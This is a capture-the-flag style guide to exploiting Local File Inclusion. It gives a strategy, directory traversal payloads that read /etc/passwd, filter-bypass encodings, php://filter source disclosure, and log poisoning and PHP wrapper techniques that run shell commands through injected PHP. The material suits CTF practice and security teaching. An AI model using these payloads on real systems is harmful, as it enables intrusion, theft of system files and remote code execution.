# Attack Guide: LFI (Local File Inclusion)
Tags: lfi, local file inclusion, file inclusion, directory traversal

## Strategy
1. Spot a parameter that loads a file: page=, file=, template=, path=, include=, doc=.
2. Try reading /etc/passwd first to confirm LFI (shows /root:x:0... if successful).
3. Traverse up directories with ../ sequences. Try varying depths (../../, ../../../).
4. If filtered: URL encoding (%2F), double encoding (%252F), or ..// variants.
5. PHP apps: try php://filter/convert.base64-encode/resource=index.php to read source.
6. Flag is usually at /flag.txt, /app/flag.txt, /var/www/html/flag.txt, /root/flag.txt.

## Payloads
- Standard: ../../../../etc/passwd
- Deep: ../../../../../../../../flag.txt
- Null byte: ../../../etc/passwd%00
- PHP filter: php://filter/convert.base64-encode/resource=index.php
- Double encoding: ..%252F..%252F..%252Fetc/passwd
- /FLAG.php, /FLAG.txt — some CTFs use uppercase

## Log Poisoning + LFI
If you can include files but can't find the flag directly:
1. Read Apache log: ?file=../../../../var/log/apache2/access.log
2. Poison the log by sending a request with PHP code in User-Agent header:
   headers={"User-Agent": "<?php system('cat /FLAG.php'); ?>"}
3. Re-include the log file — the PHP code executes and shows the flag.
4. Alternative logs: /var/log/nginx/access.log, /var/log/auth.log

## PHP Wrappers
- php://filter/convert.base64-encode/resource=FLAG.php — read source of PHP files
- php://input + POST raw PHP code (if allow_url_include=On)
- data://text/plain,<?php system('cat /flag.txt'); ?>
- expect://cat+/flag.txt (if expect wrapper enabled)
